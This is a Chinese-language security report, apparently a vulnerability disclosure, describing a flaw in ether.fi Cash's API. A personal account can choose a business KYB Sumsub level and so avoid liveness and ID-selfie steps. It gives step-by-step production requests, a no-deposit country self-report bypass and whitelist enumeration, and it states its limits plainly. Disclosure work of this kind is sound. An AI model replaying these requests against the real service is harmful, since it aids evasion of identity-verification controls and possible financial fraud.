# ether.fi Cash cash-api：Sumsub applicant 的 level 客户端可控（personal → business KYB 类型混淆）

## 一句话
`POST /api/sumsub/applicant` 把请求体里的 `level` 原样用作新建 Sumsub applicant 的等级，不校验账号类型；
个人账号可以创建 `level="KYB Onboarding"` 的企业 applicant，并让它成为自己的 `sumsubApplicantId`，
之后 WebSDK 流程只有企业材料步骤，没有自然人 IDENTITY/SELFIE（liveness）。

## 前置条件
1. 一个自建、**尚未创建过 Sumsub applicant**（`sumsubApplicantId=null`）的 personal 账号。
2. 会话四件套（直连 production.cash-api 可免掉 www 的 Vercel Security Checkpoint）：
   ```
   Cookie: session_<userId>=<sessionToken>
   X-Active-User: <userId>
   X-Account-Id: <accountId>
   X-Client-Platform: web
   Content-Type: application/json
   ```
3. 账号 country 非空、pre-KYC 门 satisfied。零入金绕过方式（与 country 自报绕过同源）：
   ```
   POST /api/v2/users/check-update-country/retail
   {"country":"BR"}
   # 201
   GET /api/pre-kyc-requirements
   # {"satisfied":true,"requirements":[]}
   ```

## 复现步骤

### 1) 用非个人等级创建 applicant
```
POST https://production.cash-api.aws.ether.fi/api/sumsub/applicant
Cookie: session_<uid>=<token>
X-Active-User: <uid>
X-Account-Id: <acc>
X-Client-Platform: web
Content-Type: application/json

{"countryCode":"BR","region":"SP","line1":"221B Baker Street","line2":"Unit 5",
 "city":"Sao Paulo","postalCode":"01000-000","phoneNumber":"+5511999999999",
 "level":"KYB Onboarding"}
```
回显（判据 1）：
```
201 {"success":true,"userId":"<uid>","applicantId":"<applicantId>","created":true}
```
`created:true` 表示这是该账号的首个 applicant —— 等级只在这一刻由客户端 level 决定。

### 2) 回读绑定关系
```
GET /api/v2/users/me
```
判据 2：`data.sumsubApplicantId == <applicantId>`，同时注意 `kycApproved` 仍是 `false`（等级混淆不等于 KYC 通过）。

### 3) 确认 Sumsub 侧的等级与流程步骤（核心判据）
```
POST /api/sumsub/access-token/user
{"levelName":"KYB Onboarding"}          # → 201，body 里是 _act-<...> JWT（jti）

GET https://api.sumsub.com/resources/sdk/state?full=true
X-Access-Token: <jti>
```
判据 3：
- `applicantReview.levelName == "KYB Onboarding"`
- `navigation` 只有 `COMPANY_DATA / COMPANY_DOCUMENTS / QUESTIONNAIRE / COMPANY_BENEFICIARIES / verificationInProgress / verificationCompleted`
- **没有** `IDENTITY`、`SELFIE` 等自然人步骤 → 该申请不要求 liveness/证件自拍

也可直接要 WebSDK 链接看等级：
```
POST /api/sumsub/websdk-link/user
{}
# 201 {"ok":true,"url":"https://in.sumsub.com/websdk/p/...","levelName":"KYB Onboarding"}
```

## 关键性质 / 判据解释
- **等级由首个 create 的 level 一次性决定**。同一账号再调
  `POST /api/sumsub/access-token/user {"levelName":"rain-consumer-flow-v3"}` 或 `{"levelName":"default-kyc"}`
  都返回 201，但各自 jti 的 `sdk/state` 仍显示 `levelName="KYB Onboarding"` —— `levelName` 只是选 token 端点，改不了已绑定的 applicant。要换等级只能换新账号重新 create。
- **对照组**：另一自建 personal 账号首次 create 时用 `level="rain-consumer-flow-v3"`，其 `sdk/state` 的 navigation 含 `IDENTITY`/`SELFIE`。两账号唯一差异是 create 时的 level → 证明等级完全由客户端输入决定。
- **等级白名单可枚举**：传非法 level → `400`，响应里带服务端 47 个合法 level 值；可在白名单内任选 `Liveness only check` / `KYB ...` 等非个人等级。
- **创建路由不被 programmatic KYC 开关挡住**：`programmatic_kyc_disabled` 只作用于 `/api/onboarding/kyc/steps`，`/api/sumsub/applicant` 不受影响。

## 影响边界（已实测，别夸大）
- `GET /api/v2/users/me` → `kycApproved:false, kycStatus:null`；onboarding/journey 的 card & banking access 均 false。
- `POST /api/fiat/<acc>/sign-up` → `401 {"message":"personal account is not KYC verified"}`。
- 未取得卡对象/BIN/额度，未观察到 KYC 门禁被直接翻真。
- 真正的风险面是：**企业 KYB 提交面（无 liveness）被暴露给个人账号**，且服务端丢失了「KYC 等级/账号类型」的一致性。若后续 KYB 审核链路不校验主体与账号类型，可延伸为用企业材料给个人账号过 KYC —— 这一步未验证。

## 阴性对照 / 常见失败原因
- `X-Active-User` 与 cookie 属主不一致 → `401 SESSION_INVALID (1258)`；`X-Account-Id` 任意值会被忽略。
- 账号已有 applicant 时再调 create：不会重新定级（等级已锁定），必须换新账号。
- `GET /api/sumsub/applicant` → 404，不要用 GET 探测。
- 想用 `access-token/user` 的 `levelName` 改等级是死路（见上）。
- country 为 null 时 create 可能被前置校验挡回，先走步骤 0 的自报国家。